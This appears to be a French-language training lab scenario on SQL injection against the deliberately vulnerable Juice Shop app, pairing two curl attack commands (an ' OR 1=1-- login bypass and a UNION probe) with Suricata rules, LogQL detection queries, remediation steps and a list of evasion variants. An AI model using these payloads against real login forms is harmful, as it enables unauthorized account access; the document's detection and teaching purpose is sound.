# Scénario 03 : injection SQL

| | |
|---|---|
| **Tactique MITRE ATT&CK** | Initial Access (TA0001) |
| **Technique** | [T1190 - Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) |
| **Faiblesse** | CWE-89 (SQL Injection), OWASP Top 10 A03 |
| **Attaquant** | `kali` (10.10.10.10) |
| **Cible** | Juice Shop (10.10.20.11:3000) |
| **Détection** | Suricata (`1030001`, `1030002`) + logs Juice Shop |
| **Profil** | `light` |

## Objectif

L'application construit ses requêtes SQL en concaténant les saisies de l'utilisateur. En injectant de la syntaxe SQL, l'attaquant modifie la logique de la requête : contournement de l'authentification, puis lecture de données.

## Attaque

```bash
# 1. Contournement de l'authentification : la condition devient toujours vraie
docker exec adlab-kali curl -s http://10.10.20.11:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  --data-raw "{\"email\":\"' OR 1=1--\",\"password\":\"x\"}"

# 2. Sonde UNION sur la recherche de produits (provoque une erreur SQL)
docker exec adlab-kali curl -s -o /dev/null -w '%{http_code}\n' -G \
  --data-urlencode "q=')) UNION SELECT 1--" http://10.10.20.11:3000/rest/products/search
```

Résultats attendus :

1. Une réponse contenant `"authentication":{"token":"eyJ...`. On est connecté en tant que **premier utilisateur de la table, l'administrateur**, sans connaître son mot de passe.
2. Un code `500` : la requête UNION n'a pas le bon nombre de colonnes. L'erreur confirme que l'entrée arrive telle quelle dans le SQL.

## Ce que la détection doit voir

| Source | Indicateur | Remarque |
|---|---|---|
| Suricata | `' OR 1=1` dans le **corps** d'une requête POST | Les logs web ne contiennent jamais le corps : seul l'IDS le voit |
| Suricata | `UNION ... SELECT` dans l'URI | Normalisée (décodage `%27`, `+`) avant comparaison |
| Juice Shop | `POST /rest/user/login` suivi d'un `200` | Connexion réussie, invisible sans le corps |
| Juice Shop | `GET /rest/products/search?q=...UNION...` → `500` | Une erreur 500 sur une recherche est suspecte |

## Règles Suricata

```
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LAB WEB SQLi tautologie dans le corps de requete"; flow:established,to_server; http.request_body; pcre:"/'\s*(or|and)\s+\d+\s*=\s*\d+/i"; classtype:web-application-attack; sid:1030001; rev:1;)
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LAB WEB SQLi UNION SELECT dans l'URI"; flow:established,to_server; http.uri; pcre:"/union(\s|\+|\/\*.*?\*\/)+(all(\s|\+)+)?select/i"; classtype:web-application-attack; sid:1030002; rev:1;)
```

- `http.request_body` : Suricata réassemble le corps HTTP, que les logs d'accès n'enregistrent pas. C'est l'intérêt d'un IDS réseau.
- `pcre` : expression régulière compatible Perl. `\s*` tolère les espaces, `/i` ignore la casse (`Or`, `oR`…).
- `\/\*.*?\*\/` : couvre l'évasion classique `UNION/**/SELECT` (commentaire SQL à la place de l'espace).

## Requêtes LogQL

```logql
# Erreurs serveur sur la recherche : signe d'injection
{job="juice-shop"} |~ "/rest/products/search.*\" 500 "

# Mots-clés SQL dans les URL (encodées dans les logs)
{job="juice-shop"} |~ "(?i)union(\\+|%20)+select"
```

## Remédiation

1. **Requêtes paramétrées** (*prepared statements*) ou ORM utilisé correctement : la saisie n'est jamais interprétée comme du SQL. C'est **la** correction ; le reste est de la défense en profondeur.
2. **Validation des entrées** côté serveur (format e-mail, longueur…).
3. **Ne pas renvoyer les erreurs SQL** au client.
4. **Moindre privilège** sur le compte de base de données.
5. **WAF** (ModSecurity + OWASP CRS) en complément, pas en remplacement.

## Limites de la détection

- Les variantes sont infinies : `' OR 'a'='a`, `' OR 2>1`, `'||1#`, encodage double, injection aveugle par délai (`SLEEP(5)`). Une règle à motif fixe n'en couvre qu'une partie.
- En **HTTPS**, Suricata ne voit rien sans terminaison TLS en amont (reverse proxy). Dans la vraie vie, la détection applicative (WAF, logs applicatifs) est indispensable.
- Les faux positifs existent : un nom comme `O'Neil OR 1=1` dans un champ libre.
